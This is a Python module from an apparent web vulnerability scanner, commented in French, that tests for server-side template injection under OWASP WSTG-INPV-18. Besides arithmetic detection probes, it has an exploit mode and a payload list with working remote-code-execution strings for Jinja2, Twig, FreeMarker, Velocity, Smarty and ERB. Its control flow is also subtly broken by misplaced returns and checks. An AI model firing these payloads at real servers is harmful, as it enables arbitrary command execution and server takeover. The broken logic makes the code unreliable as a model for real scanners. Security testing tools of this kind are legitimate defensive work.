# modules/inpv/inpv_18.py
"""
WSTG-INPV-18: Testing for Server Side Template Injection (SSTI)
OWASP Web Security Testing Guide v4.2
Version: Production 1.0
"""

import re
from typing import List, Dict, Optional
import urllib.parse

from modules.base import BaseModule, Vulnerability, Severity
from utils.payload_loader import load_payloads
from core.exceptions import ModuleExecutionError

class WSTG_INPV_18(BaseModule):
    """
    Module de test pour les injections de templates (SSTI)
    Détecte les vulnérabilités dans les moteurs de templates
    """

    def __init__(self, target: str, config: Dict):
        super().__init__(target, config)
        self.name = "Server Side Template Injection (SSTI)"
        self.wstg_id = "WSTG-INPV-18"
        self.description = "Test for server-side template injection vulnerabilities"

        # Payloads par moteur
        self.payloads = {
        'jinja2': load_payloads('ssti_jinja2.txt'),
        'twig': load_payloads('ssti_twig.txt'),
        'freemarker': load_payloads('ssti_freemarker.txt'),
        'velocity': load_payloads('ssti_velocity.txt'),
        'smarty': load_payloads('ssti_smarty.txt'),
        'handlebars': load_payloads('ssti_handlebars.txt'),
        'mustache': load_payloads('ssti_mustache.txt'),
        'eruby': load_payloads('ssti_eruby.txt')
        }

        # Payloads de détection (arithmétique)
        self.detection_payloads = [
        '{{7*7}}',
        '${7*7}',
        '{{7*\'7\'}}',
        '<%= 7*7 %>',
        '#{7*7}',
        '*{7*7}',
        '{{config}}',
        '{{self}}',
        '${7*7}',
        '{{7*7}}'
        ]

        # Signatures par moteur
        self.engine_signatures = {
        'jinja2': ['49', '{{7*7}}', 'TemplateSyntaxError'],
        'twig': ['49', '{{7*7}}', 'Twig_Error_Syntax'],
        'freemarker': ['49', '${7*7}', 'FreeMarker template error'],
        'velocity': ['49', '#set($x=7*7)$x', 'org.apache.velocity'],
        'smarty': ['49', '{$smarty.version}', 'Smarty error'],
        'handlebars': ['49', '{{7*7}}', 'Parse error'],
        'mustache': ['49', '{{7*7}}', 'Mustache error'],
        'eruby': ['49', '<%= 7*7 %>', 'Erubis::Error']
        }

    async def scan(self) -> List[Vulnerability]:
        """
        Mode scan - Détection des SSTI
        """
        self.logger.info(f" Scan SSTI sur {self.target}")

        try:
            # 1. Trouver les points d'entrée
            entry_points = await self._find_entry_points()
            self.logger.info(f" {len(entry_points)} points d'entrée")

            # 2. Tester avec des payloads de détection
            for point in entry_points:
                await self._test_ssti(point)

            return self.vulnerabilities

        except Exception as e:
            self.logger.error(f"Erreur lors du scan: {e}")
            raise ModuleExecutionError(self.wstg_id, str(e))

    async def exploit(self) -> List[Vulnerability]:
        """
        Mode exploitation - RCE via SSTI
        """
        self.logger.info(f" Exploitation SSTI sur {self.target}")

        confirmed = []

        for vuln in self.vulnerabilities:
            if vuln.engine_detected:
                # Tenter d'exécuter des commandes
                cmd_output = await self._execute_command(vuln)

                if cmd_output:
                    vuln.confirmed = True
                    vuln.severity = Severity.CRITICAL
                    vuln.cvss = 9.5
                    vuln.command_output = cmd_output
                    vuln.manual_check = self._get_manual_verification(vuln)
                    confirmed.append(vuln)

                    return confirmed

    async def _find_entry_points(self) -> List[Dict]:
        """
        Trouve les points d'entrée
        """
        entry_points = []

        # URLs avec paramètres
        if '?' in self.target:
            base, query = self.target.split('?', 1)
            params = query.split('&')

            for param in params:
                if '=' in param:
                    name, value = param.split('=', 1)
                    entry_points.append({
                    'url': base,
                    'method': 'GET',
                    'parameter': name,
                    'original_value': value,
                    'type': 'url'
                    })

                    # Crawler pour trouver d'autres paramètres
                    try:
                        response, status, headers = await self.http.get(self.target)
                        forms = self._extract_forms(response)

                        for form in forms:
                            for field in form['fields']:
                                entry_points.append({
                                'url': form['action'],
                                'method': form['method'],
                                'parameter': field['name'],
                                'type': 'form',
                                'form_data': form
                                })

                    except Exception as e:
                        self.logger.debug(f"Erreur crawling: {e}")

                        return entry_points

        return entry_points
    async def _test_ssti(self, point: Dict):
        """
        Teste un point pour SSTI
        """
        url = point['url']
        param = point['parameter']
        method = point.get('method', 'GET')

        for payload in self.detection_payloads:
            try:
                encoded = urllib.parse.quote(payload)

                if method.upper() == 'GET':
                    test_url = f"{url}?{param}={encoded}"
                    response, status, headers = await self.http.get(test_url)
                else:
                    data = {param: payload}
                    response, status, headers = await self.http.post(url, data=data)

                    # Vérifier si le calcul a été exécuté
                    engine_detected = self._detect_engine(response)

                    if engine_detected or '49' in response:
                        vuln = Vulnerability(
                        id=f"{self.wstg_id}-{len(self.vulnerabilities)+1}",
                        name="Server Side Template Injection (SSTI)",
                        description=f"Parameter '{param}' allows template injection",
                        severity=Severity.CRITICAL,
                        cvss=9.0,
                        url=url,
                        parameter=param,
                        method=method,
                        payload=payload,
                        engine_detected=engine_detected,
                        evidence=f"Template execution detected with '{payload}'",
                        solution=self._get_solution(),
                        references=[
                        "https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/18-Testing_for_Server_Side_Template_Injection",
                        "https://portswigger.net/web-security/server-side-template-injection"
                        ]
                        )
                        self.vulnerabilities.append(vuln)
                        break

            except Exception as e:
                continue

    def _detect_engine(self, response: str) -> Optional[str]:
        """
        Détecte le moteur de template utilisé
        """
        for engine, signatures in self.engine_signatures.items():
            for sig in signatures:
                if sig in response:
                    return engine
                    return None

    async def _execute_command(self, vuln: Vulnerability) -> Optional[str]:
        """
        Tente d'exécuter une commande via SSTI
        """
        url = vuln.url
        param = vuln.parameter
        method = vuln.method
        engine = vuln.engine_detected

        # Payloads RCE par moteur
        rce_payloads = {
        'jinja2': "{{config.__class__.__init__.__globals__['os'].popen('id').read()}}",
        'twig': "{{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('id')}}",
        'freemarker': "<#assign ex='freemarker.template.utility.Execute'?new()>${ex('id')}",
        'velocity': "#set($e='exp')$e.getClass().forName('java.lang.Runtime').getMethod('getRuntime',null).invoke(null,null).exec('id')",
        'smarty': "{system('id')}",
        'eruby': "<%= system('id') %>"
        }

        if engine in rce_payloads:
            payload = rce_payloads[engine]
            encoded = urllib.parse.quote(payload)

            try:
                if method.upper() == 'GET':
                    test_url = f"{url}?{param}={encoded}"
                    response, status, headers = await self.http.get(test_url)
                else:
                    response, status, headers = await self.http.post(url, data={param: payload})

                    # Extraire la sortie de la commande
                    if 'uid=' in response or 'gid=' in response:
                        return response[:500]

            except Exception as e:
                pass

            return None

    def _extract_forms(self, html: str) -> List[Dict]:
        """
        Extrait les formulaires du HTML
        """
        import re
        forms = []

        form_pattern = r'<form.*?</form>'
        input_pattern = r'<input.*?>'

        for form_html in re.findall(form_pattern, html, re.DOTALL | re.IGNORECASE):
            method_match = re.search(r'method=["\'](.*?)["\']', form_html, re.IGNORECASE)
            action_match = re.search(r'action=["\'](.*?)["\']', form_html, re.IGNORECASE)

            fields = []
            for input_html in re.findall(input_pattern, form_html, re.IGNORECASE):
                name_match = re.search(r'name=["\'](.*?)["\']', input_html, re.IGNORECASE)
                type_match = re.search(r'type=["\'](.*?)["\']', input_html, re.IGNORECASE)

                if name_match:
                    fields.append({
                    'name': name_match.group(1),
                    'type': type_match.group(1) if type_match else 'text'
                    })

                    forms.append({
                    'action': action_match.group(1) if action_match else self.target,
                    'method': method_match.group(1).upper() if method_match else 'GET',
                    'fields': fields
                    })

                    return forms

    def _get_manual_verification(self, vuln: Vulnerability) -> Dict:
        """
        Génère les instructions de vérification manuelle
        """
        return {
        'title': f"Vérification manuelle SSTI sur {vuln.parameter}",
        'steps': [
        f"1. Test de base: {vuln.url}?{vuln.parameter}={{{{7*7}}}}",
        "2. Si '49' apparaît, SSTI confirmé",
        "3. Identifiez le moteur:",
        " - Jinja2: {{7*7}}",
        " - Twig: {{7*7}}",
        " - Freemarker: ${7*7}",
        " - Velocity: #set($x=7*7)$x",
        "4. Pour RCE, essayez les payloads spécifiques au moteur"
        ],
        'payloads_by_engine': """
        # Jinja2 (Python)
        {{7*7}}
        {{config}}
        {{self.__class__.__mro__}}
        {{''.__class__.__mro__[2].__subclasses__()}}
        {{config.__class__.__init__.__globals__['os'].popen('id').read()}}

        # Twig (PHP)
        {{7*7}}
        {{_self.env.registerUndefinedFilterCallback('exec')}}
        {{_self.env.getFilter('id')}}
        {{_self.env.registerUndefinedFilterCallback('system')}}
        {{_self.env.getFilter('id')}}

        # Freemarker (Java)
        ${7*7}
        ${7*7}
        <#assign ex='freemarker.template.utility.Execute'?new()>${ex('id')}

        # Velocity (Java)
        #set($x=7*7)$x
        #set($e='exp')$e.getClass().forName('java.lang.Runtime').getMethod('getRuntime',null).invoke(null,null).exec('id')

        # Smarty (PHP)
        {$smarty.version}
        {system('id')}
        {php}echo system('id');{/php}

        # ERB (Ruby)
        <%= 7*7 %>
        <%= system('id') %>
        """,
        'risk': "Exécution de code arbitraire (RCE), compromission totale",
        'impact': "Prise de contrôle du serveur, exfiltration de données"
        }

    def _get_solution(self) -> str:
        """
        Retourne la solution pour corriger la vulnérabilité
        """
        return """
        Pour corriger les SSTI:

        1. Ne pas utiliser de templates avec des entrées utilisateur

        2. Si nécessaire:
        - Utiliser un sandboxing strict
        - Limiter les fonctionnalités du template
        - Désactiver les fonctions dangereuses

        3. Validation:
        - Liste blanche des caractères autorisés
        - Échapper les caractères spéciaux: { } $ < %

        4. Moteurs sécurisés:
        - Utiliser des moteurs avec auto-escape
        - Jinja2 avec sandbox activé
        - Twig avec sandbox

        5. WAF/Règles:
        - Bloquer les patterns {{, }}, ${, <%,
        - Détecter les tentatives d'exploration
        """
